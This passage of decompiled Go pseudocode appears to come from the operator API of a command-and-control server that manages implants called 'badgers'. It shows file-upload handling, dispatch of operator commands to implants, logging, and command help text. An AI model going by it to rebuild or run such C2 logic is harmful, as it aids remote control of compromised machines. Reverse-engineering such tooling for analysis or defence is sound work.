        v60 = v139;
        goto LABEL_94;
      }
    }
    v61 = runtime.gcWriteBarrier1();
    v60 = v139;
    *v61 = v139;
    goto LABEL_94;
  }
  if ( *(RTYPE **)v170._0 == &RTYPE_string )
  {
    v39 = *(__int64 **)(v170._0 + 8LL);
    v40 = *v39;
    v41 = v39[1];
  }
  else
  {
    v41 = 0;
    v40 = 0;
  }
  v188 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v40, v41);
  if ( v188._3 != 0 )
  {
    v132 = v42;
    v114 = v188._3;
    v145 = 0;
    v146 = 0;
    v171 = runtime.concatstring2(0, "uploads/", 8, v128.cap, v111);
    v43 = runtime.convTstring(v171._0, v171._1);
    *(_QWORD *)&v145 = &RTYPE_string;
    *((_QWORD *)&v145 + 1) = v43;
    if ( v114 != 0 )
      v44 = *(_QWORD *)(v114 + 8);
    else
      v44 = 0;
    *(_QWORD *)&v146 = v44;
    *((_QWORD *)&v146 + 1) = v132;
    v172 = fmt.Sprintf("Error decoding upload buffer: %s: %v", 36, &v145, 2, 2);
    v116 = v172._1;
    v139 = (uint8 *)v172._0;
    v156 = (`struct { F uintptr; .autotmp_112 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_111 string }`);
    v156->.F = (uintptr)main.br_set_bgr_upload.func2;
    v156->.autotmp_112.len = v116;
    if ( dword_B89DB0 == 0 )
    {
      v45 = v139;
LABEL_63:
      v156->.autotmp_112.str = v45;
      runtime.newproc(v156);
      v14 = 0;
      goto LABEL_148;
    }
LABEL_62:
    v46 = runtime.gcWriteBarrier1();
    v45 = v139;
    *v46 = v139;
    goto LABEL_63;
  }
  v109 = v188._2;
  v108 = v188._1;
  v128.array = (uint8 *)v188._0;
  v173 = os.OpenFile(v120, v164._1, 1026, 511);
  if ( v173._1 != 0 )
  {
    v131 = v47;
    v113 = v173._1;
    v145 = 0;
    v146 = 0;
    v177 = runtime.concatstring2(0, "uploads/", 8, v128.cap, v111);
    v55 = runtime.convTstring(v177._0, v177._1);
    *(_QWORD *)&v145 = &RTYPE_string;
    *((_QWORD *)&v145 + 1) = v55;
    if ( v113 != 0 )
      v56 = *(_QWORD *)(v113 + 8);
    else
      v56 = 0;
    *(_QWORD *)&v146 = v56;
    *((_QWORD *)&v146 + 1) = v131;
    v178 = fmt.Sprintf("Error opening file: %s: %v", 26, &v145, 2, 2);
    v116 = v178._1;
    v139 = (uint8 *)v178._0;
    v156 = (`struct { F uintptr; .autotmp_112 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_112 string }`);
    v156->.F = (uintptr)main.br_set_bgr_upload.func3;
    v156->.autotmp_112.len = v116;
    if ( dword_B89DB0 == 0 )
    {
      v45 = v139;
      goto LABEL_63;
    }
    goto LABEL_62;
  }
  v144[0] = main.br_set_bgr_upload.func4;
  v144[1] = v173._0;
  v147 = (__int64 (**)(void))v144;
  v48 = (os.File *)v173._0;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    v138 = (os.File *)v173._0;
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v48 = v138;
  }
  v49 = v48;
  v190.array = v128.array;
  v190.len = v108;
  v190.cap = v109;
  v175 = `os.(*File).Write`(v49, v190)._1;
  tab = v175.tab;
  v137 = v175.tab;
  data = v175.data;
  v50 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v50 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v50);
    tab = v137;
  }
  if ( tab != nullptr )
  {
    v145 = 0;
    v146 = 0;
    v174 = runtime.concatstring2(0, "uploads/", 8, v128.cap, v111);
    v51 = runtime.convTstring(v174._0, v174._1);
    *(_QWORD *)&v145 = &RTYPE_string;
    *((_QWORD *)&v145 + 1) = v51;
    if ( v137 != nullptr )
      v52 = *((_QWORD *)v137 + 1);
    else
      v52 = 0;
    *(_QWORD *)&v146 = v52;
    *((_QWORD *)&v146 + 1) = data;
    v176 = fmt.Sprintf("Error writing file: %s: %v", 26, &v145, 2, 2);
    v116 = v176._1;
    v139 = (uint8 *)v176._0;
    v157 = (`struct { F uintptr; .autotmp_114 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_114 string }`);
    v157->.F = (uintptr)main.br_set_bgr_upload.func5;
    v157->.autotmp_114.len = v116;
    if ( dword_B89DB0 != 0 )
    {
      v54 = runtime.gcWriteBarrier1();
      v53 = v139;
      *v54 = v139;
    }
    else
    {
      v53 = v139;
    }
    v157->.autotmp_114.str = v53;
    runtime.newproc(v157);
  }
  v14 = 1;
LABEL_148:
  v99 = v14;
  result = main.write_websocket(v143, v119);
  if ( (v99 & 1) != 0 )
    return (*v147)();
  return result;
}


/* ---- main.br_set_bgr_upload.func1  @ ./brute_badger_api.go:1916  ---- */


/* ---- main.br_set_bgr_upload.func2  @ ./brute_badger_api.go:1923  ---- */


/* ---- main.br_set_bgr_upload.func3  @ ./brute_badger_api.go:1927  ---- */


/* ---- main.br_set_bgr_upload.func4  @ ./brute_badger_api.go:1929  ---- */


/* ---- main.br_set_bgr_upload.func5  @ ./brute_badger_api.go:1934  ---- */


/* ---- main.br_set_bgr_upload.func6  @ ./brute_badger_api.go:1943  ---- */


/* ---- main.br_set_bgr_upload.func7  @ ./brute_badger_api.go:1968  ---- */


/* ---- main.br_set_bgr_upload.func8  @ ./brute_badger_api.go:1978  ---- */


/* ---- main.br_set_bgr_cmd  @ ./brute_badger_api.go:1996  ---- */
// main.br_set_bgr_cmd
__int64 __golang main.br_set_bgr_cmd(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  __int64 v13; // rdx
  RTYPE *v14; // rsi
  void *v15; // r8
  __int64 v16; // rdx
  __int64 v17; // r9
  const char *v18; // r10
  __int64 v19; // r9
  __int64 v20; // rdx
  __int64 v21; // r9
  _QWORD *v22; // rax
  _QWORD *v23; // rax
  __int64 *v24; // rdx
  __int64 v25; // rbx
  __int64 result; // rax
  void *v27; // r12
  _DWORD *v28; // r13
  _QWORD *v29; // rax
  void *v30; // rdx
  __int64 v31; // rax
  __int64 v32; // rcx
  void **v33; // rdx
  void *v34; // r8
  void **v35; // r11
  __int64 v36; // rax
  __int64 v37; // rax
  __int64 v38; // rax
  __int64 v39; // rax
  __int64 v40; // rax
  __int64 v41; // rax
  __int64 v42; // rax
  __int64 v43; // rax
  __int64 v44; // rax
  __int64 v45; // rax
  __int64 v46; // rax
  __int64 v47; // rax
  __int64 v48; // rax
  __int64 v49; // rax
  __int64 v50; // rax
  __int64 v51; // rax
  __int64 v52; // rax
  __int64 v53; // rax
  __int64 v54; // rax
  __int64 v55; // rax
  __int64 v56; // rax
  __int64 v57; // rax
  __int64 v58; // rax
  __int64 v59; // rax
  __int64 v60; // rax
  void *v61; // rsi
  _BYTE *v62; // rdi
  __int64 v63; // rax
  __int64 v64; // rax
  __int64 v65; // rax
  __int64 v66; // rax
  __int64 v67; // rax
  __int64 v68; // rax
  __int64 v69; // rax
  _QWORD *v70; // rax
  void *v71; // rdx
  _QWORD *v72; // rax
  void *v73; // rcx
  _QWORD *v74; // rax
  __int64 v75; // rcx
  void **v76; // r11
  __int64 v77; // rax
  __int64 v78; // rax
  __int64 v79; // rax
  __int64 v80; // rbx
  __int64 v81; // rax
  __int64 v82; // rax
  __int64 v83; // rax
  __int64 v84; // rax
  __int64 v85; // rax
  __int64 v86; // rax
  __int64 v87; // rax
  __int64 v88; // rax
  __int64 v89; // rbx
  __int64 v90; // rax
  __int64 v91; // rbx
  __int64 v92; // rax
  __int64 v93; // rbx
  __int64 v94; // rax
  __int64 v95; // rbx
  __int64 v96; // rax
  __int64 v97; // rbx
  __int64 v98; // rax
  __int64 v99; // rbx
  __int64 v100; // [rsp+70h] [rbp-340h]
  __int64 v101; // [rsp+78h] [rbp-338h]
  RTYPE *v102; // [rsp+80h] [rbp-330h]
  __int64 v103; // [rsp+88h] [rbp-328h]
  __int64 v104; // [rsp+88h] [rbp-328h]
  __int64 v105; // [rsp+90h] [rbp-320h] BYREF
  __int64 v106; // [rsp+98h] [rbp-318h]
  __int64 v107; // [rsp+A0h] [rbp-310h]
  _QWORD *v108; // [rsp+A8h] [rbp-308h]
  void **v109; // [rsp+B0h] [rbp-300h]
  __int64 v110; // [rsp+B8h] [rbp-2F8h]
  const char *v111; // [rsp+C0h] [rbp-2F0h]
  void *v112; // [rsp+C8h] [rbp-2E8h]
  __int64 v113; // [rsp+D0h] [rbp-2E0h]
  __int64 v114; // [rsp+D8h] [rbp-2D8h]
  __int64 v115; // [rsp+E0h] [rbp-2D0h]
  __int64 v116; // [rsp+E8h] [rbp-2C8h]
  __int64 v117; // [rsp+F0h] [rbp-2C0h]
  __int64 v118; // [rsp+F8h] [rbp-2B8h]
  __int64 v119; // [rsp+100h] [rbp-2B0h]
  __int64 v120; // [rsp+108h] [rbp-2A8h]
  __int64 v121; // [rsp+110h] [rbp-2A0h]
  __int128 v122; // [rsp+118h] [rbp-298h] BYREF
  __int128 v123; // [rsp+128h] [rbp-288h]
  __int128 v124; // [rsp+138h] [rbp-278h] BYREF
  __int128 v125; // [rsp+148h] [rbp-268h]
  __int128 v126; // [rsp+158h] [rbp-258h]
  _QWORD v127[12]; // [rsp+168h] [rbp-248h] BYREF
  __int64 v128; // [rsp+1C8h] [rbp-1E8h]
  _QWORD v129[14]; // [rsp+1D0h] [rbp-1E0h]
  _QWORD v130[15]; // [rsp+240h] [rbp-170h]
  _QWORD v131[15]; // [rsp+2B8h] [rbp-F8h]
  _BYTE v132[120]; // [rsp+330h] [rbp-80h] BYREF
  __int64 v133; // [rsp+3B8h] [rbp+8h]
  __int64 v134; // [rsp+3C0h] [rbp+10h]
  __int64 v135; // [rsp+3C0h] [rbp+10h]
  __int64 v136; // [rsp+3C8h] [rbp+18h]
  __int64 v137; // [rsp+3C8h] [rbp+18h]
  __int64 v138; // [rsp+3D0h] [rbp+20h]
  __int64 v139; // [rsp+3D8h] [rbp+28h]
  _2__DWORDs v140; // 0:kr58_8.8
  _2__DWORDs v141; // 0:kr178_8.8
  _2__DWORDs v142; // 0:kr300_8.8
  _2__DWORDs v143; // 0:kr308_8.8
  __QWORD__BYTE v144; // 0:kr00_16.16
  __QWORD__BYTE v145; // 0:kr10_16.16
  __QWORD__BYTE v146; // 0:kr20_16.16
  __QWORD__BYTE v147; // 0:kr60_16.16
  __QWORD__BYTE v148; // 0:kr70_16.16
  _2__QWORDs v149; // 0:kr80_16.16
  _2__QWORDs v150; // 0:kr90_16.16
  _2__QWORDs v151; // 0:krA0_16.16
  _2__QWORDs v152; // 0:krB0_16.16
  _2__QWORDs v153; // 0:krC0_16.16
  _2__QWORDs v154; // 0:krD0_16.16
  _2__QWORDs v155; // 0:krE0_16.16
  _2__QWORDs v156; // 0:krF0_16.16
  _2__QWORDs v157; // 0:kr100_16.16
  _2__QWORDs v158; // 0:kr110_16.16
  _2__QWORDs v159; // 0:kr120_16.16
  _2__QWORDs v160; // 0:kr130_16.16
  _2__QWORDs v161; // 0:kr140_16.16
  _2__QWORDs v162; // 0:kr150_16.16
  __QWORD__BYTE v163; // 0:kr180_16.16
  _2__QWORDs v164; // 0:kr190_16.16
  _2__QWORDs v165; // 0:kr1A0_16.16
  _2__QWORDs v166; // 0:kr1B0_16.16
  _2__QWORDs v167; // 0:kr1C0_16.16
  _2__QWORDs v168; // 0:kr1D0_16.16
  _2__QWORDs v169; // 0:kr1E0_16.16
  _2__QWORDs v170; // 0:kr1F0_16.16
  _2__QWORDs v171; // 0:kr200_16.16
  _2__QWORDs v172; // 0:kr210_16.16
  _2__QWORDs v173; // 0:kr220_16.16
  _2__QWORDs v174; // 0:kr230_16.16
  _2__QWORDs v175; // 0:kr240_16.16
  _2__QWORDs v176; // 0:kr250_16.16
  _2__QWORDs v177; // 0:kr260_16.16
  _2__QWORDs v178; // 0:kr270_16.16
  _2__QWORDs v179; // 0:kr280_16.16
  _2__QWORDs v180; // 0:kr290_16.16
  _2__QWORDs v181; // 0:kr2A0_16.16
  _2__QWORDs v182; // 0:kr2B0_16.16
  _2__QWORDs v183; // 0:kr2C0_16.16
  _2__QWORDs v184; // 0:kr2D0_16.16
  _2__QWORDs v185; // 0:kr2E0_16.16
  _2__QWORDs v186; // 0:kr2F0_16.16
  _2__QWORDs v187; // 0:kr310_16.16
  _2__QWORDs v188; // 0:kr320_16.16
  _2__QWORDs v189; // 0:kr330_16.16
  _2__QWORDs v190; // 0:kr340_16.16
  _2__QWORDs v191; // 0:kr350_16.16
  _2__QWORDs v192; // 0:kr380_16.16
  _2__QWORDs v193; // 0:kr390_16.16
  _2__QWORDs v194; // 0:kr3A0_16.16
  _2__QWORDs v195; // 0:kr3B0_16.16
  _2__QWORDs v196; // 0:kr3C0_16.16
  _2__QWORDs v197; // 0:kr3D0_16.16
  _2__QWORDs v198; // 0:kr3E0_16.16
  _2__QWORDs v199; // 0:kr3F0_16.16
  _2__QWORDs v200; // 0:kr400_16.16
  _2__QWORDs v201; // 0:kr410_16.16
  _2__QWORDs v202; // 0:kr420_16.16
  _2__QWORDs v203; // 0:kr430_16.16
  _2__QWORDs v204; // 0:kr440_16.16
  _2__QWORDs v205; // 0:kr450_16.16
  _2__QWORDs v206; // 0:kr460_16.16
  _2__QWORDs v207; // 0:kr470_16.16
  _2__QWORDs v208; // 0:kr480_16.16
  _2__QWORDs v209; // 0:kr490_16.16
  _2__QWORDs v210; // 0:kr4A0_16.16
  _3__QWORDs v211; // 0:kr40_24.24
  _3__QWORDs v212; // 0:kr160_24.24
  _3__QWORDs v213; // 0:kr360_24.24

  while ( (unsigned __int64)&v105 <= *(_QWORD *)(v5 + 16) )
  {
    v133 = a1;
    v135 = a2;
    v137 = a3;
    v138 = a4;
    v139 = a5;
    runtime.morestack_noctxt();
    a1 = v133;
    a2 = v135;
    a3 = v137;
    a4 = v138;
    a5 = v139;
  }
  v136 = a3;
  v134 = a2;
  v121 = a4;
  v120 = a5;
  v107 = a1;
  v110 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v110, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v110, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v119 = runtime.convT64(v107);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v110, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v119;
    *v12 = (void *)v119;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v119;
  }
  v10[1] = v11;
  v144 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v120, "bgr_cmd", 7);
  if ( v144._1 == 0 )
  {
    v69 = v110;
    return main.write_websocket(v121, v69);
  }
  if ( *(RTYPE **)v144._0 == &`RTYPE_map[string]interface {}` )
    v13 = *(_QWORD *)(v144._0 + 8LL);
  else
    v13 = 0;
  if ( *(RTYPE **)v144._0 != &`RTYPE_map[string]interface {}` )
  {
    v69 = v110;
    return main.write_websocket(v121, v69);
  }
  v114 = v13;
  v145 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v13, "badger", 6);
  v14 = *(RTYPE **)v145._0;
  if ( v145._1 == 0 )
  {
    v69 = v110;
    return main.write_websocket(v121, v69);
  }
  v113 = *(_QWORD *)(v145._0 + 8LL);
  v102 = v14;
  v146 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v114, &unk_84C135, 3);
  if ( v146._1 == 0 )
  {
    v69 = v110;
    return main.write_websocket(v121, v69);
  }
  if ( v102 == &RTYPE_string )
  {
    v15 = *(void **)v113;
    v16 = *(_QWORD *)(v113 + 8);
  }
  else
  {
    v16 = 0;
    v15 = nullptr;
  }
  if ( v102 != &RTYPE_string )
  {
    v69 = v110;
    return main.write_websocket(v121, v69);
  }
  if ( *(RTYPE **)v146._0 == &RTYPE_string )
  {
    v17 = *(_QWORD *)(v146._0 + 8LL);
    v18 = *(const char **)v17;
    v19 = *(_QWORD *)(v17 + 8);
  }
  else
  {
    v19 = 0;
    v18 = nullptr;
  }
  if ( *(RTYPE **)v146._0 != &RTYPE_string )
  {
    v69 = v110;
    return main.write_websocket(v121, v69);
  }
  v100 = v19;
  v111 = v18;
  v101 = v16;
  v112 = v15;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v16 = v101;
    v15 = v112;
  }
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v15, v16)._1 != 0 )
  {
    v22 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v112, v101);
    if ( (RTYPE *)*v22 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*v22, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v23 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v22[1], "b_arch", 6);
    if ( (RTYPE *)*v23 != &RTYPE_string )
      runtime.panicdottypeE(*v23, &RTYPE_string, &`RTYPE_interface {}`);
    v24 = (__int64 *)v23[1];
    v21 = *v24;
    v20 = v24[1];
  }
  else
  {
    v20 = 0;
    v21 = 0;
  }
  v106 = v20;
  v117 = v21;
  v25 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v25 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v25);
  v211 = strings.genSplit(v111, v100, &unk_910A68, 1, 0, -1);
  if ( (__int64)v211._1 > 1 && *(_QWORD *)(v211._0 + 24LL) == 0 )
    return main.write_websocket(v121, v110);
  if ( v100 == 0 )
  {
    v69 = v110;
    return main.write_websocket(v121, v69);
  }
  memset(v132, 0, sizeof(v132));
  if ( v211._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v109 = (void **)v211._0;
  v147 = runtime.mapaccess2_faststr(
           &`RTYPE_map[string]main.badger_cmd_struct`,
           qword_B591D0,
           *(_QWORD *)v211._0,
           *(_QWORD *)(v211._0 + 8LL));
  LOBYTE(v89) = v147._1;
  qmemcpy(v132, (const void *)v147._0, sizeof(v132));
  qmemcpy(v131, v132, sizeof(v131));
  if ( v147._1 == 0 )
  {
    main.write_websocket(v121, v110);
LABEL_64:
    v213 = main.parse_bgr_cmd(v134, v136, v112, v101, v111, v100, v117, v106, 1);
    if ( LOBYTE(v213._0) != 0 )
    {
      v110 = runtime.makemap_small(v213._0);
      v70 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v110, "access", 6);
      *v70 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v71 = (void *)v70[1];
        *runtime.gcWriteBarrier1() = v71;
      }
      v70[1] = &unk_B2D6C8;
      v72 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v110, "status", 6);
      *v72 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v73 = (void *)v72[1];
        *runtime.gcWriteBarrier1() = v73;
      }
      v72[1] = &unk_B2D6C8;
      v119 = runtime.convT64(v107);
      v74 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v110, "task", 4);
      *v74 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v76 = runtime.gcWriteBarrier2();
        v75 = v119;
        *v76 = (void *)v119;
        v76[1] = (void *)v74[1];
      }
      else
      {
        v75 = v119;
      }
      v74[1] = v75;
      v69 = v110;
    }
    else
    {
      v116 = v213._1;
      v105 = v213._2;
      v61 = v109[1];
      v62 = *v109;
      if ( v61 == &unk_3 && (*(_WORD *)v62 == 25971 && v62[2] == 116 || *(_WORD *)v62 == 25959 && v62[2] == 116)
        || v61 == &unk_5 && *(_DWORD *)v62 == 1634036835 && v62[4] == 114 )
      {
        v124 = 0;
        v125 = 0;
        v126 = 0;
        v63 = runtime.convTstring(v134, v136);
        *(_QWORD *)&v124 = &RTYPE_string;
        *((_QWORD *)&v124 + 1) = v63;
        v64 = runtime.convTstring(v111, v100);
        *(_QWORD *)&v125 = &RTYPE_string;
        *((_QWORD *)&v125 + 1) = v64;
        v65 = runtime.convTstring(v116, v105);
        *(_QWORD *)&v126 = &RTYPE_string;
        *((_QWORD *)&v126 + 1) = v65;
        v192 = fmt.Sprintf("[input] %s => %s (%s)", 21, &v124, 3, 3);
        main.badger_logger(v192._0, v192._1, v112, v101, 1);
      }
      else
      {
        v124 = 0;
        v125 = 0;
        v126 = 0;
        v66 = runtime.convTstring(v134, v136);
        *(_QWORD *)&v124 = &RTYPE_string;
        *((_QWORD *)&v124 + 1) = v66;
        v67 = runtime.convTstring(*v109, v109[1]);
        *(_QWORD *)&v125 = &RTYPE_string;
        *((_QWORD *)&v125 + 1) = v67;
        v68 = runtime.convTstring(v116, v105);
        *(_QWORD *)&v126 = &RTYPE_string;
        *((_QWORD *)&v126 + 1) = v68;
        v193 = fmt.Sprintf("[input] %s => %s (%s)", 21, &v124, 3, 3);
        main.badger_logger(v193._0, v193._1, v112, v101, 1);
      }
      v69 = v110;
    }
    return main.write_websocket(v121, v69);
  }
  v27 = v109[1];
  v28 = *v109;
  if ( v27 == &unk_4 && *v28 == 1886152040 )
  {
    v29 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v110, "status", 6);
    *v29 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v30 = (void *)v29[1];
      *runtime.gcWriteBarrier1() = v30;
    }
    v29[1] = &unk_B2D6C8;
    if ( (__int64)v211._1 > 1 )
    {
      memset(v132, 0, sizeof(v132));
      v148 = runtime.mapaccess2_faststr(&`RTYPE_map[string]main.badger_cmd_struct`, qword_B591D0, v109[2], v109[3]);
      qmemcpy(v132, (const void *)v148._0, sizeof(v132));
      if ( v148._1 != 0 )
      {
        qmemcpy(
          v131,
          (const void *)runtime.mapaccess1_faststr(
                          &`RTYPE_map[string]main.badger_cmd_struct`,
                          qword_B591D0,
                          v109[2],
                          v109[3]),
          sizeof(v131));
        v33 = v109;
        v34 = v109[2];
        v109[1] = v109[3];
        if ( dword_B89DB0 != 0 )
        {
          v35 = runtime.gcWriteBarrier2();
          *v35 = v34;
          v35[1] = *v33;
        }
        *v33 = v34;
      }
      v123 = 0;
      *(_QWORD *)&v122 = &RTYPE_string;
      *((_QWORD *)&v122 + 1) = &sDescription_0;
      v36 = runtime.convTstring(v131[0], v131[1]);
      *(_QWORD *)&v123 = &RTYPE_string;
      *((_QWORD *)&v123 + 1) = v36;
      v149 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
      v115 = v149._0;
      v123 = 0;
      *(_QWORD *)&v122 = &RTYPE_string;
      *((_QWORD *)&v122 + 1) = &off_910E40;
      v37 = runtime.convTstring(v131[4], v131[5]);
      *(_QWORD *)&v123 = &RTYPE_string;
      *((_QWORD *)&v123 + 1) = v37;
      v150 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
      v151 = runtime.concatstring2(0, v115, v149._1, v150._0, v150._1);
      v115 = v151._0;
      v123 = 0;
      *(_QWORD *)&v122 = &RTYPE_string;
      *((_QWORD *)&v122 + 1) = &off_910E50;
      v38 = runtime.convTstring(v131[6], v131[7]);
      *(_QWORD *)&v123 = &RTYPE_string;
      *((_QWORD *)&v123 + 1) = v38;
      v152 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
      v153 = runtime.concatstring2(0, v115, v151._1, v152._0, v152._1);
      v115 = v153._0;
      v123 = 0;
      *(_QWORD *)&v122 = &RTYPE_string;
      *((_QWORD *)&v122 + 1) = &off_910E60;
      v39 = runtime.convTstring(v131[8], v131[9]);
      *(_QWORD *)&v123 = &RTYPE_string;
      *((_QWORD *)&v123 + 1) = v39;
      v154 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
      v155 = runtime.concatstring2(0, v115, v153._1, v154._0, v154._1);
      v115 = v155._0;
      v123 = 0;
      *(_QWORD *)&v122 = &RTYPE_string;
      *((_QWORD *)&v122 + 1) = &off_910E70;
      v40 = runtime.convTstring(v131[10], v131[11]);
      *(_QWORD *)&v123 = &RTYPE_string;
      *((_QWORD *)&v123 + 1) = v40;
      v156 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
      v157 = runtime.concatstring2(0, v115, v155._1, v156._0, v156._1);
      v115 = v157._0;
      v140 = strconv.FormatInt(v131[12], 10);
      LODWORD(v90) = v140._0;
      LODWORD(v91) = v140._1;
      v123 = 0;
      *(_QWORD *)&v122 = &RTYPE_string;
      *((_QWORD *)&v122 + 1) = &sMinimumArgsReq;
      v41 = runtime.convTstring(v90, v91);
      *(_QWORD *)&v123 = &RTYPE_string;
      *((_QWORD *)&v123 + 1) = v41;
      v158 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
      v159 = runtime.concatstring2(0, v115, v157._1, v158._0, v158._1);
      v115 = v159._0;
      v123 = 0;
      *(_QWORD *)&v122 = &RTYPE_string;
      *((_QWORD *)&v122 + 1) = &off_910E90;
      v42 = runtime.convTstring(v131[13], v131[14]);
      *(_QWORD *)&v123 = &RTYPE_string;
      *((_QWORD *)&v123 + 1) = v42;
      v160 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
      v161 = runtime.concatstring2(0, v115, v159._1, v160._0, v160._1);
      v92 = v161._0;
      v93 = v161._1;
    }
    else
    {
      memset(v127, 0, sizeof(v127));
      runtime.mapiterinit(&`RTYPE_map[string]main.badger_cmd_struct`, qword_B591D0, v127);
      v31 = 0;
      v32 = 0;
      while ( v127[0] != 0 )
      {
        v104 = v31;
        v115 = v32;
        v79 = *(_QWORD *)v127[0];
        v80 = *(_QWORD *)(v127[0] + 8LL);
        v128 = *(_QWORD *)v127[1];
        qmemcpy(v129, (const void *)(v127[1] + 8LL), sizeof(v129));
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910EA0;
        v81 = runtime.convTstring(v79, v80);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v81;
        v195 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v196 = runtime.concatstring2(0, v115, v104, v195._0, v195._1);
        v118 = v196._0;
        v107 = v196._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &sDescription_0;
        v82 = runtime.convTstring(v128, v129[0]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v82;
        v197 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v198 = runtime.concatstring2(0, v118, v107, v197._0, v197._1);
        v118 = v198._0;
        v107 = v198._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E40;
        v83 = runtime.convTstring(v129[3], v129[4]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v83;
        v199 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v200 = runtime.concatstring2(0, v118, v107, v199._0, v199._1);
        v118 = v200._0;
        v107 = v200._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E50;
        v84 = runtime.convTstring(v129[5], v129[6]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v84;
        v201 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v202 = runtime.concatstring2(0, v118, v107, v201._0, v201._1);
        v118 = v202._0;
        v107 = v202._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E60;
        v85 = runtime.convTstring(v129[7], v129[8]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v85;
        v203 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v204 = runtime.concatstring2(0, v118, v107, v203._0, v203._1);
        v118 = v204._0;
        v107 = v204._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &off_910E70;
        v86 = runtime.convTstring(v129[9], v129[10]);
        *(_QWORD *)&v123 = &RTYPE_string;
        *((_QWORD *)&v123 + 1) = v86;
        v205 = fmt.Sprintf("[+] %-23s: %s\n", 14, &v122, 2, 2);
        v206 = runtime.concatstring2(0, v118, v107, v205._0, v205._1);
        v118 = v206._0;
        v107 = v206._1;
        v143 = strconv.FormatInt(v129[11], 10);
        LODWORD(v98) = v143._0;
        LODWORD(v99) = v143._1;
        v123 = 0;
        *(_QWORD *)&v122 = &RTYPE_string;
        *((_QWORD *)&v122 + 1) = &sMinimumArgsReq;
